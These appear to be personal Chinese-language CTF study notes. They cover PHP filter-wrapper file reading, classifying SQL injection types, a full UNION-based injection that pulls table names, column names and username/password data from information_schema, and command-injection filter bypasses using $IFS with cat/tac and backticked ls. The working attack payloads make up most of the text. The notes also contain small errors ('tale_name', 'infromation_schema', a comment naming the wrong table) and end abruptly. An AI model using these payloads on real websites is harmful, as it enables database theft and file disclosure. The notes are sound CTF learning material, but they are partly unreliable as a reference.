

php://filter/convert.base64-encode/resource=<文件名>
用php伪协议吧文件读出来，然后解码得到文件的内容



php://filter/convert.base64-encode/resource=<文件名>




sql注入

1'  报错 为 单引号字符型注入  1' --+
1"  报错 为 双引号字符型注入  1" --+
1 and 1=2  报错 为 数字型型注入  1 --+
1') 得到 1')) 为 括号未闭合 1') --+



单引号字符型注入

1' order by <数字> --+
这是对当前列数（数字）进行排序，从而得到数据有几列，进行联合查询。


这里假设只有3列，也就是第4列报错，使用联合查询。
1' union select 1,2,3 --+
这里如果用1的话，会导致得到的信息不对

我们需要将1替换为不存在的表名，如-1或者4，等等都可以。


--->			二编 2026/9/18		<---

?wllm=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='test_db'--+

group_concat(table_name)	 	将多行的 table_name 合并成一个字符串返回
from infromation_schema.tables	从 information_schema.tables 里面查找
where table_schema='<名字>'		查 <名字> 所有的表

比如说得到了这两个表名
geekuser,l0ve1ysq1
那我们就需要这样查

?wllm=-1' union select 1,2,group_concat(column_name) from information_schema.columns where tale_name='geekuser'--+

group_concat(column_name) 		把多行 column_name 合并成一个字符串
from information_schema.columns 	从 information_schema.tables 里面查找
where table_name='geekuser'		查 geekuser 的表内容


比如这个我们得到了三列的名字
id,username,password

要得到里面的内容
我们用

?wllm=-1' union select 1,2,group_concat(id,username,password) from geekuser --+


之后我们随便








空格绕过
$IFS

还有读所有文件
cat$IFS`ls`

那如果cat給禁用了
反向输出
tac$IFS`ls`













